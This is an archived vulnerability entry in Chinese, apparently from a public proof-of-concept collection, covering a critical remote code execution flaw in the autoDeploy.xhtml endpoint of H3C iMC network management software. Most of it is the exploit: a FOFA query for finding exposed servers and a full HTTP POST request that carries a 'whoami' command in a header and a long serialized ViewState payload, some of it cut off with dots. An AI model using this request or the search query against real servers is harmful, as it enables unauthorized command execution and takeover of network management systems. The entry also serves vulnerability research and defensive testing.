---
title: H3C-iMC智能管理中心autoDeploy.xhtml存在远程代码执行漏洞
cve: ''
severity: 严重
type: 远程命令执行
vendor: ''
product: H3C-iMC智能管理中心
published: '2024-08-10'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-7903.html
biupoc_url: https://poc.biu.life/ti/PhZqRab1JBhTIWtl8N00w3okF199H93zaHKGTYqjq_0Zd5jSmX9F-d19HeCdODnSuQpd-oBNMi9oiA8mE-Ksex4oZrdCRT4DxcMhrep76jMLB-JRo3ZTqHRt7FDHP_qQ-E8
references: []
---

# H3C-iMC智能管理中心autoDeploy.xhtml存在远程代码执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/PhZqRab1JBhTIWtl8N00w3okF199H93zaHKGTYqjq_0Zd5jSmX9F-d19HeCdODnSuQpd-oBNMi9oiA8mE-Ksex4oZrdCRT4DxcMhrep76jMLB-JRo3ZTqHRt7FDHP_qQ-E8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：远程命令执行
- **影响产品**：H3C-iMC智能管理中心
- **收录日期**：2024-08-10
- **PoC 状态**：Public

## 描述

H3CiMC智能管理中心是一款基于B/S架构推出的综合网络管理产品。IMC以网络管理为核心，特别强调网络中的各种资源、用户和网络服务。其目标是为网络管理员提供一种集成资源、用户和网络服务的网络管理解决方案，实现对网络的端到端管理。H3C-iMC智能管理中心autoDeploy.xhtml存在远程代码执行漏洞，攻击者可以利用该漏洞在服务器上执行恶意代码控制整个服务器。

## PoC

```http
# H3C-iMC智能管理中心autoDeploy.xhtml存在远程代码执行漏洞







## fofa



```javascript

(title="用户自助服务" && body="/selfservice/javax.faces.resource/") || body="/selfservice/index.xhtml"

```



## poc



```java

POST /imc/dc3dtopo/dc2dtopo/autoDeploy.xhtml;.png HTTP/1.1

Host: 

User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/94.0.2558.72 Safari/537.36

Accept-Ldwk: bG91ZG9uZ3dlbmt1

Content-Type: application/x-www-form-urlencoded

Connection: close

Via: whoami

 

javax.faces.ViewState=8SzWaaoxnkq9php028NtXbT98DEcA...Uh57HB/L8xz6eq%2b4sy0rUOuOdM5ccd2J6LPx8c6%2b53QkrX...jpFKgVnp07bad4n6CCBW8l98QIKwByAhLYdU2VpB/voaa....2oU%2burahQDFE8mIaFvmwyKOHiwyovIHCVymqKwNdWXm3iHLhYEQXL4....k3z7MWm%2bwbV2Dc9TXV4rs8E6M7ZvVM3B0pORK8vAhd2iLBkgFhGHw9ZgOwifGnyMzfxlU....gG4chEOg57teuLurMPrulbEVBAEl7rRwobqvxb91sG%2bGMrGWFL5%2bwFvE56x7UEzHtE/o0IRtzTKi/EFnamrPT1046e7L8jABKDB/LjCX2qAOmqQkIz4gXrEFnHHYZ9LZc7t9ZZPNT...JZjummuZuror/zwPbnsApwXlYsn2hDAZ7QlOBunA3t7omeOTI5keWXvmOH8eoEEN//SlmQblwhBZ7kSHPvStq0ZciiPptEzVjQ/k/gU2QbCSc7yG0MFbhcJEDQj4yKyJ/yTnOOma....KuNzZl%2bPpEua%2b28h2YCKipVb5S/wOCrg%2bKD3DUFCbdWHQRqDaZyvYsc8C0X7fzutiVUlSB7OdGoCjub9WuW0d2eeDWZmOt3Wunms3SwAbE7R%2bonCRVS8tiYWF8qiQS%2bl0k8Gw/Hz6Njpfe0upLIAtPFNDuSf69qGg4isEmY2FtoSQTdD8vU0BdJatHrBArPgo9Qsp0jSJBlUz2OqteQg05PYO6gEBXVj/RiTBHI1/pOzlcE0wVZcLUHnxGNvckSCTiT....nWbkWGJ8AYCvrM0PHZ/BYcKKRf3rMHoIqcAN%2bORMhXcmAXRcvq29c5xqoOuvrMSJPDZmbZhcm/99crGJSO5HxXQder9WKm2tVBaDLEC9ulpWyICJYgfxayoWkt6vwPcq2Tn20vn5RDpfqJKLNLbrV8g7JDRUUyW%2b....R6PRNunKhfJHvHcXAZ73mkCUf7cMUbNhqCbLSGP/D%2bqpqWXk5ZWjsT4tQ9tFH9uvPIaNB7FlcFXI2I2A9oPoY0ltif%2bb8BdPXVfpuZq8boHE4hY%2b33BIl%2bIa%2bov6nyMmGIzCKYeRbfDJtk/45EXvink6BIgA/205la6vvqKTGQ32o1AtepBgKei....604cVvbEP7UKor09Gz61mryE4D%2biXG1prZGCT3LEtdASuCkmf4RTEc5wks2In3ElZSZl8zf3RsHA0dgbvrpnXe2wLPI%2bUCAGO%2biOG9/%2bbCQJQNFmykkyRbmslfcilUxZ%2bIg%2bQuOs9FlMod2ICrkktOFFeZWNeznx737S8H4Nf2%2bp2QNHY2I6GFGtWpqjeZ%2bGmb1euM5Tzi06eJ.......koPrjkDT9VPoxCgpRMQl06x7NShkos7BCI9fV1%2b17t5gWZvqAYzeQUsZLaiBXaZfuUtPuBmbq1re/dB/VgSOn4QX%2b8AwwDjtfazsHw4aIdh4e2a1y/Ou2ZiI//EzkwIBksY6CluuPgocdvtOfNiWcXsfYs3UKLmL/48A4Ls0OF1TrQK4UnfCYt.....1DGrwzfXnM9vLHznFaJenqvLY3yTiKN5SSVxvGwvhmp6PFW4Jj7G8NXdr/zN7HyC9Eg1Y1jKP7uiO%2bGM2U/etvMOCKwnfP2MnbznP378fZHf1H9yiVVrn%2bm%2b0u8PV.....2MsOTgS6B7C8ItflgSfJz5dkJ8IssRAcY%2bu/2QjrW95BBMSRPu2EaCUm1IpuszXEwHYgDizWPzDB0hSRgCEjncpGhPX3i10bK4/snBaBcAxAa1e2er2LDe/4WgaIwc9w2wKn3wXY5B87BKF5/Xq30....NNf6EMRrQ9154rEkCJb4IU4sFsTuyYlfZatlV%2bC2HM7u7FEbdVvr6yYK4oQqvfPmF5yRplwAYUQAvr1jwLbGYxhGaTy14UUrtvoyph5Sqebk2YTKjKX4U7xX5ha4YbyoVIMSRzdvB6YXDY3BId%2bgmMWZtTf2UE%2b9UAx/7g30pQNXA....FP1adq6ySd4x3dGVCe4YJcYe2gKWYVcWj5XPwUSt2fxdshzgFnjjqmRgxowH2u2nZU0xG539lnxIOlB

```
```

独立文件：[`pocs/2024/2024_h3c-imc智能管理中心autodeploy-xhtml存在远程代码执行漏洞.http`](../../pocs/2024/2024_h3c-imc智能管理中心autodeploy-xhtml存在远程代码执行漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-7903.html
- 无
